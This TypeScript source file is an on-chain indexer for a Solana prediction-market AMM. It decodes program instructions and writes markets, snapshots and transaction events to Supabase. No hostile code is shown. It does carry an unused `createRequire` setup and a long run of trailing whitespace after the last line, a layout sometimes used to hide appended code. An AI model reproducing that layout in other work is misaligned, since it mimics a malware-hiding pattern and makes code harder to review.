import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import "dotenv/config";

import { collectSignatures } from "./pagination.js";
import { decodePmAmmInstruction } from "./instruction-definitions.js";
import { createClient } from "@supabase/supabase-js";
import { Connection, PublicKey } from "@solana/web3.js";
import {
  createReadOnlyPmAmmClient,
  computeMarketState,
} from "@prediction-perps/pm-amm-sdk";

const SUPABASE_URL = process.env.SUPABASE_URL;
const SUPABASE_SERVICE_ROLE_KEY = process.env.SUPABASE_SERVICE_ROLE_KEY;

const RPC_URL =
  process.env.SOLANA_RPC_URL || "https://api.devnet.solana.com";

const PROGRAM_ID =
  process.env.PM_AMM_PROGRAM_ID ||
  "GV1FMGHRYBjQLaghE5fnGuYCuCcpdt3GD5xEX3TwN16y";

const COLLATERAL_MINT =
  process.env.PM_AMM_COLLATERAL_MINT ||
  "3WQ8hCqTNwjrh8WzE2XyoZoUrd1miPcwWfMkmFPUMEWZ";

function positiveInt(
  name: string,
  fallback: number,
  max = Number.MAX_SAFE_INTEGER,
): number {
  const value = Number(process.env[name] || fallback);

  if (
    !Number.isSafeInteger(value) ||
    value < 1 ||
    value > max
  ) {
    throw new Error(`Invalid ${name}: expected an integer between 1 and ${max}`);
  }

  return value;
}

const POLL_MS = positiveInt("INDEXER_POLL_MS", 15000);
const TX_LIMIT = positiveInt("INDEXER_TX_LIMIT", 100, 1000);
const MARKETS_PER_CYCLE = positiveInt(
  "INDEXER_MARKETS_PER_CYCLE",
  25,
  500,
);
const DB_BATCH_SIZE = positiveInt("INDEXER_DB_BATCH_SIZE", 100, 500);
const MARKET_REFRESH_MS = positiveInt(
  "INDEXER_MARKET_REFRESH_MS",
  60000,
);
const SNAPSHOT_INTERVAL_MS = positiveInt(
  "INDEXER_SNAPSHOT_INTERVAL_MS",
  60000,
);

const RUN_ONCE = process.env.INDEXER_RUN_ONCE === "true";
const REDECODE_EXISTING =
  process.env.INDEXER_REDECODE_EXISTING === "true";
const REDECODE_BATCH_SIZE = positiveInt(
  "INDEXER_REDECODE_BATCH_SIZE",
  50,
  100,
);
const REDECODE_MAX_RUNTIME_MS = positiveInt(
  "INDEXER_REDECODE_MAX_RUNTIME_MS",
  50 * 60 * 1000,
  50 * 60 * 1000,
);

if (!SUPABASE_URL || !SUPABASE_SERVICE_ROLE_KEY) {
  console.error(
    "Missing SUPABASE_URL or SUPABASE_SERVICE_ROLE_KEY. Indexer requires service-role access.",
  );
  process.exit(1);
}

const supabase = createClient(
  SUPABASE_URL,
  SUPABASE_SERVICE_ROLE_KEY,
  {
    auth: { persistSession: false },
  },
);

const connection = new Connection(RPC_URL, "confirmed");

const pm = createReadOnlyPmAmmClient({
  rpcUrl: RPC_URL,
  programId: PROGRAM_ID,
  collateralMint: COLLATERAL_MINT,
});

type CursorRow = {
  id: string;
  last_signature: string | null;
  last_slot: number | null;
  metadata: Record<string, any> | null;
};

type SignatureInfo = {
  signature: string;
  slot: number;
  blockTime: number | null;
  err: unknown;
};

type MarketRecord = {
  market_pda: string;
};

let lastMarketRefreshAt = 0;
let lastSnapshotAt = 0;

let shutdownRequested = false;
let sleepTimer: ReturnType<typeof setTimeout> | undefined;
let finishSleep: (() => void) | undefined;

function chunks<T>(items: T[], size: number): T[][] {
  const result: T[][] = [];

  for (let i = 0; i < items.length; i += size) {
    result.push(items.slice(i, i + size));
  }

  return result;
}

async function getCursor(id: string): Promise<CursorRow | null> {
  const { data, error } = await supabase
    .from("indexer_cursors")
    .select("id,last_signature,last_slot,metadata")
    .eq("id", id)
    .maybeSingle();

  if (error) throw error;

  return data as CursorRow | null;
}

async function setCursor(
  id: string,
  patch: {
    last_signature?: string | null;
    last_slot?: number | null;
    metadata?: Record<string, any>;
  },
): Promise<void> {
  const { error } = await supabase
    .from("indexer_cursors")
    .upsert(
      {
        id,
        ...patch,
        updated_at: new Date().toISOString(),
      },
      { onConflict: "id" },
    );

  if (error) throw error;
}

async function upsertInBatches(
  table: string,
  rows: Record<string, any>[],
  conflictColumn: string,
  options?: { ignoreDuplicates?: boolean },
): Promise<void> {
  for (const batch of chunks(rows, DB_BATCH_SIZE)) {
    const { error } = await supabase
      .from(table)
      .upsert(batch, {
        onConflict: conflictColumn,
        ignoreDuplicates: options?.ignoreDuplicates ?? false,
      });

    if (error) {
      throw new Error(`${table} upsert failed: ${error.message}`);
    }
  }
}

async function insertSnapshotBatches(
  rows: Record<string, any>[],
): Promise<void> {
  for (const batch of chunks(rows, DB_BATCH_SIZE)) {
    const { error } = await supabase
      .from("market_snapshots")
      .upsert(batch, {
        onConflict: "market_pda,slot",
        ignoreDuplicates: true,
      });

    if (error) {
      throw new Error(`market_snapshots upsert failed: ${error.message}`);
    }
  }
}

async function loadAllMarkets(): Promise<MarketRecord[]> {
  const markets: MarketRecord[] = [];

  for (let offset = 0; ; offset += 500) {
    const { data, error } = await supabase
      .from("markets")
      .select("market_pda")
      .order("market_pda")
      .range(offset, offset + 499);

    if (error) throw error;

    markets.push(...((data || []) as MarketRecord[]));

    if (!data || data.length < 500) break;
  }

  return markets;
}

/**
 * Refresh on-chain market accounts and persist them in batches.
 * Metadata rows are inserted only when missing, preserving user-edited metadata.
 */
async function refreshMarkets(): Promise<{
  indexed: number;
  total: number;
  snapshots: number;
}> {
  const markets = await pm.fetchAllMarkets(443);

  const matchingMarkets = markets.filter(
    (market) =>
      market.account.collateralMint.toBase58() === COLLATERAL_MINT,
  );

  const now = new Date().toISOString();
  const slot = await connection.getSlot("confirmed");
  const captureSnapshots =
    Date.now() - lastSnapshotAt >= SNAPSHOT_INTERVAL_MS;

  const marketRows: Record<string, any>[] = [];
  const metadataRows: Record<string, any>[] = [];
  const snapshotRows: Record<string, any>[] = [];

  for (const market of matchingMarkets) {
    const account: any = market.account;
    const marketPda = market.publicKey.toBase58();
    const state = computeMarketState(account);

    const endTimestamp = Number(account.endTs.toString());

    if (!Number.isFinite(endTimestamp)) {
      throw new Error(`Invalid end timestamp for market ${marketPda}`);
    }

    marketRows.push({
      market_pda: marketPda,
      market_id: account.marketId.toString(),
      market_name:
        new TextDecoder()
          .decode(new Uint8Array(account.name || []))
          .replace(/\0/g, "")
          .trim() || null,
      authority: account.authority.toBase58(),
      collateral_mint: account.collateralMint.toBase58(),
      yes_mint: account.yesMint.toBase58(),
      no_mint: account.noMint.toBase58(),
      vault: account.vault.toBase58(),
      end_ts: new Date(endTimestamp * 1000).toISOString(),
      initial_price_bps: account.initialPriceBps,
      resolved: account.resolved,
      winning_side: account.winningSide,
      updated_at: now,
    });

    metadataRows.push({
      market_pda: marketPda,
      source: "onchain",
      updated_at: now,
    });

    if (captureSnapshots) {
      snapshotRows.push({
        market_pda: marketPda,
        slot,
        signature: null,
        yes_price: state.yesPrice,
        no_price: state.noPrice,
        reserve_yes: state.x,
        reserve_no: state.y,
        l_eff: state.lEff,
        captured_at: now,
      });
    }
  }

  await upsertInBatches(
    "markets",
    marketRows,
    "market_pda",
  );

  await upsertInBatches(
    "market_metadata",
    metadataRows,
    "market_pda",
    { ignoreDuplicates: true },
  );

  if (snapshotRows.length > 0) {
    await insertSnapshotBatches(snapshotRows);
    lastSnapshotAt = Date.now();
  }

  await setCursor("pmamm-markets", {
    last_slot: slot,
    last_signature: null,
    metadata: {
      indexed_markets: matchingMarkets.length,
      total_program_markets: markets.length,
      refreshed_at: now,
    },
  });

  lastMarketRefreshAt = Date.now();

  return {
    indexed: matchingMarkets.length,
    total: markets.length,
    snapshots: snapshotRows.length,
  };
}


const SWAP_DIRECTIONS = [
  "UsdcToYes",
  "UsdcToNo",
  "YesToUsdc",
  "NoToUsdc",
  "YesToNo",
  "NoToYes",
] as const;

function decodeInstructionData(value: unknown): Buffer {
  if (typeof value === "string") {
    return decodeBase58(value);
  }

  if (Buffer.isBuffer(value)) {
    return value;
  }

  if (value instanceof Uint8Array) {
    return Buffer.from(value);
  }

  if (
    Array.isArray(value) &&
    value.every((byte) => Number.isInteger(byte) && byte >= 0 && byte <= 255)
  ) {
    return Buffer.from(value);
  }

  throw new Error("Unsupported instruction data representation");
}

function decodeBase58(value: string): Buffer {
  const alphabet = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz";
  let number = 0n;

  for (const char of value) {
    const digit = alphabet.indexOf(char);
    if (digit < 0) throw new Error("Invalid base58 instruction data");
    number = number * 58n + BigInt(digit);
  }

  const bytes: number[] = [];

  while (number > 0n) {
    bytes.unshift(Number(number & 255n));
    number >>= 8n;
  }

  let leadingZeros = 0;
  while (leadingZeros < value.length && value[leadingZeros] === "1") {
    leadingZeros++;
  }

  return Buffer.from([
    ...new Array(leadingZeros).fill(0),
    ...bytes,
  ]);
}

function readUnsignedLE(data: Buffer, offset: number, size: number): string | null {
  if (data.length < offset + size) return null;

  let value = 0n;

  for (let i = size - 1; i >= 0; i--) {
    value = (value << 8n) | BigInt(data[offset + i]);
  }

  return value.toString();
}

function tokenBalanceDelta(meta: any, accountIndex: number | undefined): bigint | null {
  if (accountIndex === undefined || !meta) return null;

  const before = (meta.preTokenBalances || []).find(
    (item: any) => item.accountIndex === accountIndex,
  );

  const after = (meta.postTokenBalances || []).find(
    (item: any) => item.accountIndex === accountIndex,
  );

  if (!before && !after) return null;

  const beforeAmount = BigInt(before?.uiTokenAmount?.amount || "0");
  const afterAmount = BigInt(after?.uiTokenAmount?.amount || "0");

  return afterAmount - beforeAmount;
}

function publicKeyString(value: any): string | null {
  if (!value) return null;

  if (typeof value === "string") return value;

  if (typeof value.toBase58 === "function") {
    return value.toBase58();
  }

  return String(value);
}

async function decodeTransactionRow(
  signature: SignatureInfo,
  marketPda: string,
  ingestedAt: string,
): Promise<Record<string, any>> {
  const fallback = {
    signature: signature.signature,
    slot: signature.slot,
    block_time: signature.blockTime
      ? new Date(signature.blockTime * 1000).toISOString()
      : null,
    market_pda: marketPda,
    signer: null,
    action: signature.err ? "unknown_error" : "pmamm_tx",
    status: signature.err ? "failed" : "confirmed",
    amount_raw: null,
    metadata: {},
    raw: signature as any,
    ingested_at: ingestedAt,
  };

  try {
    const transaction = await connection.getTransaction(
      signature.signature,
      {
        commitment: "confirmed",
        maxSupportedTransactionVersion: 0,
      },
    );

    if (!transaction) {
      return {
        ...fallback,
        metadata: { decode_reason: "rpc_transaction_unavailable" },
      };
    }

    const message: any = transaction.transaction.message;
    const meta: any = transaction.meta;

    // Failed transactions must never contribute to activity metrics.
    if (signature.err || meta?.err) {
      return {
        ...fallback,
        status: "failed",
        raw: {
          ...signature,
          transaction_error: meta?.err || signature.err,
        },
      };
    }

    let accountKeys: any[];

    if (typeof message.getAccountKeys === "function") {
      const keys = message.getAccountKeys({
        accountKeysFromLookups: meta?.loadedAddresses,
      });

      accountKeys = Array.from(
        { length: keys.length },
        (_, index) => keys.get(index),
      );
    } else {
      accountKeys = message.accountKeys || [];
    }

    const compiled = message.compiledInstructions || message.instructions || [];
    const instructions = [
      ...compiled.map((instruction: any, instructionIndex: number) => ({
        instruction,
        instructionIndex,
        instructionType: "top_level",
        parentInstructionIndex: undefined as number | undefined,
      })),
      ...(meta?.innerInstructions || []).flatMap(
        (group: any) =>
          (group.instructions || []).map(
            (instruction: any, innerIndex: number) => ({
              instruction,
              instructionIndex: `inner:${group.index}:${innerIndex}`,
              instructionType: "inner",
              parentInstructionIndex: group.index as number,
            }),
          ),
      ),
    ];

    const events: Record<string, any>[] = [];
    let sawProgramInstruction = false;
    let sawUnknownDiscriminator = false;
    let sawMatchingMarketInstruction = false;

    for (const entry of instructions) {
      const {
        instruction,
        instructionIndex,
        instructionType,
        parentInstructionIndex,
      } = entry;
      const programIndex = instruction.programIdIndex;
      const programAddress = publicKeyString(accountKeys[programIndex]);

      if (programAddress !== PROGRAM_ID) continue;

      sawProgramInstruction = true;

      const data = decodeInstructionData(instruction.data);
      if (data.length < 8) {
        sawUnknownDiscriminator = true;
        continue;
      }

      const indexes: number[] =
        instruction.accounts || instruction.accountKeyIndexes || [];

      const decodedInstruction = decodePmAmmInstruction(data, indexes);

      if (!decodedInstruction) {
        sawUnknownDiscriminator = true;
        continue;
      }

      const { definition, accountMap, legIndex } = decodedInstruction;

      const instructionMarket = publicKeyString(
        accountKeys[accountMap.market],
      );

      if (instructionMarket !== marketPda) continue;

      sawMatchingMarketInstruction = true;

      const signerIndex =
        accountMap.signer ?? accountMap.authority;

      const signer = publicKeyString(
        signerIndex === undefined ? null : accountKeys[signerIndex],
      );

      let action = "pmamm_tx";
      let amountRaw: string | null = null;
      const metadata: Record<string, any> = {
        instruction: definition.name,
        ...(legIndex !== undefined ? { leg_index: legIndex } : {}),
      };

      if (definition.name === "initialize_market") {
        action = "createMarket";
        metadata.market_id = readUnsignedLE(data, 8, 8);
        metadata.end_ts = readUnsignedLE(data, 16, 8);
        metadata.initial_price_bps = readUnsignedLE(data, data.length - 2, 2);
      }

      if (definition.name === "swap") {
        action = "swap";

        const directionIndex = data[8];
        const direction = SWAP_DIRECTIONS[directionIndex];

        const requestedAmount = readUnsignedLE(data, 9, 8);
        const minimumOutput = readUnsignedLE(data, 17, 8);

        metadata.direction = direction || "unknown";
        metadata.requested_amount_raw = requestedAmount;
        metadata.minimum_output_raw = minimumOutput;

        const collateralDelta = tokenBalanceDelta(
          meta,
          accountMap.user_collateral,
        );

        if (collateralDelta !== null && direction) {
          const volume =
            direction === "UsdcToYes" || direction === "UsdcToNo"
              ? -collateralDelta
              : direction === "YesToUsdc" || direction === "NoToUsdc"
                ? collateralDelta
                : 0n;

          if (volume > 0n) {
            amountRaw = volume.toString();
            metadata.collateral_volume_raw = amountRaw;
          }
        }

        const daoDelta = tokenBalanceDelta(meta, accountMap.dao_usdc);
        const creatorDelta = tokenBalanceDelta(meta, accountMap.creator_usdc);

        if (daoDelta !== null) metadata.dao_fee_raw = daoDelta.toString();
        if (creatorDelta !== null) metadata.creator_fee_raw = creatorDelta.toString();

        if (daoDelta !== null && creatorDelta !== null) {
          const totalFees =
            (daoDelta > 0n ? daoDelta : 0n) +
            (creatorDelta > 0n ? creatorDelta : 0n);

          metadata.fee_raw = totalFees.toString();
        }
      }

      if (definition.name === "deposit_liquidity") {
        action = "deposit";
        amountRaw = readUnsignedLE(data, 8, 8);
      }

      if (definition.name === "withdraw_liquidity") {
        action = "withdraw";
        amountRaw = readUnsignedLE(data, 8, 16);
      }

      if (definition.name === "redeem_pair") {
        action = "redeem";
        amountRaw = readUnsignedLE(data, 8, 8);
      }

      if (definition.name === "claim_winnings") {
        action = "claimWinnings";
        amountRaw = readUnsignedLE(data, 8, 8);
      }

      if (definition.name === "claim_lp_residuals") {
        action = "claimResiduals";
      }

      if (definition.name === "resolve_market") {
        action = "resolveMarket";
        metadata.winning_side =
          data[8] === 0 ? "Yes" : data[8] === 1 ? "No" : "unknown";
      }

      if (definition.name === "accrue") {
        action = "accrue";
      }

      if (definition.name === "resolve_group_leg") {
        action = "resolveGroupLeg";
      }

      if (definition.name === "attach_leg_to_group") {
        action = "attachLegToGroup";
      }

      events.push({
        instruction_index: instructionIndex,
        instruction_type: instructionType,
        ...(parentInstructionIndex !== undefined
          ? { parent_instruction_index: parentInstructionIndex }
          : {}),
        action,
        signer,
        amount_raw: amountRaw,
        metadata,
      });
    }

    if (events.length > 0) {
      const firstEvent = events[0];

      return {
        ...fallback,
        signer: firstEvent.signer,
        action: firstEvent.action,
        status: "confirmed",
        amount_raw: firstEvent.amount_raw,
        metadata: {
          ...firstEvent.metadata,
          events,
        },
        raw: {
          ...signature,
          transaction_error: null,
        },
      };
    }

    const decodeReason = !sawProgramInstruction
      ? "no_pmamm_instruction"
      : sawUnknownDiscriminator
        ? "unknown_pmamm_discriminator"
        : !sawMatchingMarketInstruction
          ? "market_account_mismatch"
          : "no_decodable_event";

    return {
      ...fallback,
      status: "confirmed",
      metadata: { decode_reason: decodeReason },
      raw: {
        ...signature,
        transaction_error: null,
      },
    };
  } catch (error: any) {
    console.warn(
      `Transaction decode unavailable for ${signature.signature}:`,
      error?.message || error,
    );

    return fallback;
  }
}

async function toTransactionRows(
  signatures: SignatureInfo[],
  marketPda: string,
): Promise<Record<string, any>[]> {
  const ingestedAt = new Date().toISOString();
  const rows: Record<string, any>[] = [];
  const concurrency = 5;

  for (let offset = 0; offset < signatures.length; offset += concurrency) {
    const batch = signatures.slice(offset, offset + concurrency);

    const decoded = await Promise.all(
      batch.map((signature) =>
        decodeTransactionRow(signature, marketPda, ingestedAt),
      ),
    );

    rows.push(...decoded);
  }

  return rows;
}

async function persistSignatures(
  marketPda: string,
  signatures: SignatureInfo[],
): Promise<void> {
  if (signatures.length === 0) return;

  const rows = await toTransactionRows(signatures, marketPda);

  await upsertInBatches(
    "tx_events",
    rows,
    "signature,market_pda",
  );
}

/**
 * Initialize the live cursor at the current chain head.
 * Historical indexing starts independently from the newest available signature.
 */
async function initializeMarketCursor(
  marketPda: string,
): Promise<CursorRow> {
  const cursorId = `tx:${marketPda}`;
  const existing = await getCursor(cursorId);

  if (existing) return existing;

  const newest = await connection.getSignaturesForAddress(
    new PublicKey(marketPda),
    { limit: 1 },
    "confirmed",
  );

  const head = newest[0];

  const initialCursor: CursorRow = {
    id: cursorId,
    last_signature: head?.signature ?? null,
    last_slot: head?.slot ?? null,
    metadata: {
      backfill_before: null,
      backfill_complete: false,
      backfill_batches: 0,
      backfill_transactions: 0,
      backfill_started_at: new Date().toISOString(),
    },
  };

  await setCursor(cursorId, {
    last_signature: initialCursor.last_signature,
    last_slot: initialCursor.last_slot,
    metadata: initialCursor.metadata || {},
  });

  return initialCursor;
}

/**
 * Live sync is independent from historical backfill.
 * All pages newer than the saved live cursor are fetched before advancing it.
 */
async function syncLiveTransactions(
  marketPda: string,
  cursor: CursorRow,
): Promise<number> {
  // While historical backfill is incomplete, a null live cursor must
  // not trigger an unbounded scan. Historical indexing handles this market.
  // A market with no historical activity can still receive its first
  // transaction later. Check only the latest signature, never its full history.
  if (!cursor.last_signature) {
    const latest = await connection.getSignaturesForAddress(
      new PublicKey(marketPda),
      { limit: 1 },
      "confirmed",
    );

    if (latest.length === 0) return 0;

    await persistSignatures(marketPda, latest as SignatureInfo[]);

    await setCursor(`tx:${marketPda}`, {
      last_signature: latest[0].signature,
      last_slot: latest[0].slot,
      metadata: cursor.metadata || {},
    });

    return 1;
  }

  const signatures = await collectSignatures<SignatureInfo>(
    (options) =>
      connection.getSignaturesForAddress(
        new PublicKey(marketPda),
        options,
        "confirmed",
      ) as Promise<SignatureInfo[]>,
    TX_LIMIT,
    cursor.last_signature || undefined,
  );

  if (signatures.length === 0) return 0;

  // The RPC returns newest first. Persist oldest first.
  const ordered = signatures.slice().reverse();

  await persistSignatures(marketPda, ordered);

  // Advance only after every returned transaction has been persisted.
  const newest = signatures[0];

  await setCursor(`tx:${marketPda}`, {
    last_signature: newest.signature,
    last_slot: newest.slot,
    metadata: cursor.metadata || {},
  });

  return ordered.length;
}

/**
 * Historical backfill advances by exactly one RPC page per selected market.
 * The checkpoint moves only after the corresponding database write succeeds.
 */
async function backfillMarketTransactions(
  marketPda: string,
  cursor: CursorRow,
): Promise<{
  ingested: number;
  complete: boolean;
}> {
  const metadata = { ...(cursor.metadata || {}) };

  if (metadata.backfill_complete === true) {
    return { ingested: 0, complete: true };
  }

  const options: {
    limit: number;
    before?: string;
  } = {
    limit: TX_LIMIT,
  };

  if (typeof metadata.backfill_before === "string") {
    options.before = metadata.backfill_before;
  }

  const page = await connection.getSignaturesForAddress(
    new PublicKey(marketPda),
    options,
    "confirmed",
  ) as SignatureInfo[];

  if (page.length === 0) {
    metadata.backfill_complete = true;
    metadata.backfill_completed_at = new Date().toISOString();

    await setCursor(`tx:${marketPda}`, {
      metadata,
    });

    return { ingested: 0, complete: true };
  }

  // Persist the page before changing its historical checkpoint.
  await persistSignatures(marketPda, page.slice().reverse());

  const newest = page[0];
  const oldest = page[page.length - 1];

  // If the market had no activity when its cursor was created,
  // establish its live boundary from this first non-empty history page.
  const cursorPatch: {
    last_signature?: string | null;
    last_slot?: number | null;
    metadata: Record<string, any>;
  } = { metadata };

  if (!cursor.last_signature) {
    cursorPatch.last_signature = newest.signature;
    cursorPatch.last_slot = newest.slot;
  }

  metadata.backfill_before = oldest.signature;
  metadata.backfill_batches =
    Number(metadata.backfill_batches || 0) + 1;
  metadata.backfill_transactions =
    Number(metadata.backfill_transactions || 0) + page.length;
  metadata.last_backfill_at = new Date().toISOString();

  // A short page means the RPC has returned the oldest available page.
  if (page.length < TX_LIMIT) {
    metadata.backfill_complete = true;
    metadata.backfill_completed_at = new Date().toISOString();
  }

  cursorPatch.metadata = metadata;

  await setCursor(`tx:${marketPda}`, cursorPatch);

  return {
    ingested: page.length,
    complete: metadata.backfill_complete === true,
  };
}

/**
 * Persistent round-robin scheduling prevents the first markets from
 * monopolizing every cycle, including after an indexer restart.
 */
async function selectMarketsForCycle(
  markets: MarketRecord[],
): Promise<{
  selected: MarketRecord[];
  nextOffset: number;
}> {
  if (markets.length === 0) {
    return { selected: [], nextOffset: 0 };
  }

  const scheduler = await getCursor("scheduler:transactions");
  const storedOffset = Number(
    scheduler?.metadata?.next_offset ?? 0,
  );

  const start =
    Number.isSafeInteger(storedOffset) && storedOffset >= 0
      ? storedOffset % markets.length
      : 0;

  const count = Math.min(MARKETS_PER_CYCLE, markets.length);
  const selected: MarketRecord[] = [];

  for (let i = 0; i < count; i++) {
    selected.push(markets[(start + i) % markets.length]);
  }

  return {
    selected,
    nextOffset: (start + count) % markets.length,
  };
}

async function processTransactionMarkets(): Promise<{
  marketsProcessed: number;
  liveTransactions: number;
  historicalTransactions: number;
  historicalComplete: number;
  failures: number;
}> {
  const markets = await loadAllMarkets();

  if (markets.length === 0) {
    return {
      marketsProcessed: 0,
      liveTransactions: 0,
      historicalTransactions: 0,
      historicalComplete: 0,
      failures: 0,
    };
  }

  const { selected, nextOffset } =
    await selectMarketsForCycle(markets);

  let liveTransactions = 0;
  let historicalTransactions = 0;
  let historicalComplete = 0;
  let failures = 0;

  for (const market of selected) {
    const marketPda = market.market_pda;

    try {
      let cursor = await initializeMarketCursor(marketPda);

      liveTransactions += await syncLiveTransactions(
        marketPda,
        cursor,
      );

      // Reload because live sync may have updated the cursor.
      cursor = (await getCursor(`tx:${marketPda}`)) || cursor;

      const backfill = await backfillMarketTransactions(
        marketPda,
        cursor,
      );

      historicalTransactions += backfill.ingested;

      if (backfill.complete) {
        historicalComplete++;
      }
    } catch (error: any) {
      failures++;

      console.error(
        "Transaction indexing failed",
        marketPda,
        error?.message || error,
      );
    }
  }

  // Move the scheduler only after the selected batch has been attempted.
  // Individual market failures retain their own unchanged transaction cursors.
  await setCursor("scheduler:transactions", {
    metadata: {
      next_offset: nextOffset,
      market_count: markets.length,
      updated_at: new Date().toISOString(),
    },
  });

  return {
    marketsProcessed: selected.length,
    liveTransactions,
    historicalTransactions,
    historicalComplete,
    failures,
  };
}

async function redecodeExistingTransactions(): Promise<{
  scanned: number;
  decoded: number;
  lastId: number;
  complete: boolean;
}> {
  const cursorId = "redecode:transactions";
  const cursor = await getCursor(cursorId);
  const metadata = { ...(cursor?.metadata || {}) };

  const lastId = Number(metadata.last_id || 0);

  const { data, error } = await supabase
    .from("tx_events")
    .select("id,signature,slot,block_time,market_pda,status,raw,action,ingested_at")
    .in("action", ["pmamm_tx", "unknown_error"])
    .not("market_pda", "is", null)
    .neq("status", "failed")
    .gt("id", lastId)
    .order("id", { ascending: true })
    .range(0, REDECODE_BATCH_SIZE - 1);

  if (error) {
    throw new Error(`Transaction re-decode query failed: ${error.message}`);
  }

  const records = data || [];

  if (records.length === 0) {
    metadata.last_pass_last_id = lastId;
    metadata.last_id = 0;
    metadata.complete = true;
    metadata.completed_at = new Date().toISOString();

    await setCursor(cursorId, { metadata });

    return {
      scanned: 0,
      decoded: 0,
      lastId,
      complete: true,
    };
  }

  const ingestedAt = new Date().toISOString();
  const decodedRows: Record<string, any>[] = [];

  for (const batch of chunks(records, 5)) {
    const decoded = await Promise.all(
      batch.map((record: any) => {
        const raw = record.raw || {};
        const blockTime = record.block_time
          ? Math.floor(new Date(record.block_time).getTime() / 1000)
          : null;

        const signature: SignatureInfo = {
          signature: record.signature,
          slot: Number(record.slot || 0),
          blockTime,
          err:
            record.status === "failed"
              ? raw.err || { previouslyFailed: true }
              : null,
        };

        return decodeTransactionRow(
          signature,
          record.market_pda,
          record.ingested_at || ingestedAt,
        );
      }),
    );

    decodedRows.push(...decoded);
  }

  // Update existing rows using their original signature/market uniqueness.
  // The original transaction IDs and ingestion timestamps remain unchanged.
  await upsertInBatches(
    "tx_events",
    decodedRows,
    "signature,market_pda",
  );

  const newestProcessedId = Number(records[records.length - 1].id);
  const complete = records.length < REDECODE_BATCH_SIZE;

  metadata.last_pass_last_id = newestProcessedId;
  metadata.last_id = complete ? 0 : newestProcessedId;
  metadata.scanned = Number(metadata.scanned || 0) + records.length;
  metadata.last_run_at = new Date().toISOString();
  metadata.complete = complete;

  if (complete) {
    metadata.completed_at = new Date().toISOString();
  } else {
    delete metadata.completed_at;
  }

  // Advance this independent checkpoint only after the upsert succeeds.
  await setCursor(cursorId, { metadata });

  return {
    scanned: records.length,
    decoded: decodedRows.filter(
      (row) => row.action !== "pmamm_tx" && row.action !== "unknown_error",
    ).length,
    lastId: newestProcessedId,
    complete,
  };
}

function requestShutdown(signal: string): void {
  if (shutdownRequested) return;

  console.log(
    `Received ${signal}. Stopping after the current operation.`,
  );

  shutdownRequested = true;

  if (sleepTimer) {
    clearTimeout(sleepTimer);
    sleepTimer = undefined;
    finishSleep?.();
    finishSleep = undefined;
  }
}

process.on("SIGTERM", () => requestShutdown("SIGTERM"));
process.on("SIGINT", () => requestShutdown("SIGINT"));

function waitForNextPoll(): Promise<void> {
  return new Promise((resolve) => {
    finishSleep = resolve;

    sleepTimer = setTimeout(() => {
      sleepTimer = undefined;
      finishSleep = undefined;
      resolve();
    }, POLL_MS);
  });
}

async function main(): Promise<void> {
  if (REDECODE_EXISTING) {
    const startedAt = Date.now();
    let scanned = 0;
    let classified = 0;
    let batches = 0;
    let lastId = 0;
    let complete = false;

    try {
      while (
        !shutdownRequested &&
        Date.now() - startedAt < REDECODE_MAX_RUNTIME_MS
      ) {
        const result = await redecodeExistingTransactions();

        batches += result.scanned > 0 ? 1 : 0;
        scanned += result.scanned;
        classified += result.decoded;
        lastId = result.lastId;
        complete = result.complete;

        console.log("Transaction re-decode batch", {
          ...result,
          cumulativeScanned: scanned,
          cumulativeClassified: classified,
          cumulativeUnclassified: scanned - classified,
          batches,
        });

        if (complete || result.scanned === 0) break;
      }

      console.log("Transaction re-decode execution summary", {
        scanned,
        classified,
        unclassified: scanned - classified,
        batches,
        lastId,
        complete,
        elapsedMs: Date.now() - startedAt,
        resumable: !complete,
      });

      if (!complete) {
        console.log(
          "Re-decode stopped before completion. The database checkpoint was preserved; run the workflow again to resume.",
        );
      }
    } catch (error: any) {
      console.error(
        "Existing transaction re-decode failed:",
        error?.message || error,
      );
      process.exitCode = 1;
    }

    console.log("PM-AMM indexer stopped after re-decode operation.");
    return;
  }

  console.log("PM-AMM indexer starting", {
    rpc: RPC_URL.replace(/\?.*$/, "?api-key=[REDACTED]"),
    programId: PROGRAM_ID,
    collateralMint: COLLATERAL_MINT,
    pollMs: POLL_MS,
    transactionPageSize: TX_LIMIT,
    marketsPerCycle: MARKETS_PER_CYCLE,
    databaseBatchSize: DB_BATCH_SIZE,
    marketRefreshMs: MARKET_REFRESH_MS,
  });

  while (!shutdownRequested) {
    try {
      let marketRefresh:
        | { indexed: number; total: number; snapshots: number }
        | null = null;

      if (
        lastMarketRefreshAt === 0 ||
        Date.now() - lastMarketRefreshAt >= MARKET_REFRESH_MS
      ) {
        marketRefresh = await refreshMarkets();
      }

      const tx = await processTransactionMarkets();

      console.log("Indexer cycle completed", {
        marketRefresh,
        ...tx,
      });

      if (tx.failures > 0) {
        process.exitCode = 1;
      }
    } catch (error) {
      console.error("Indexer cycle error:", error);

      if (RUN_ONCE) {
        process.exitCode = 1;
        break;
      }
    }

    if (RUN_ONCE) break;

    if (!shutdownRequested) {
      await waitForNextPoll();
    }
  }

  console.log("PM-AMM indexer stopped cleanly.");
}

main().catch((error) => {
  console.error("Fatal indexer error:", error);
  process.exitCode = 1;
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                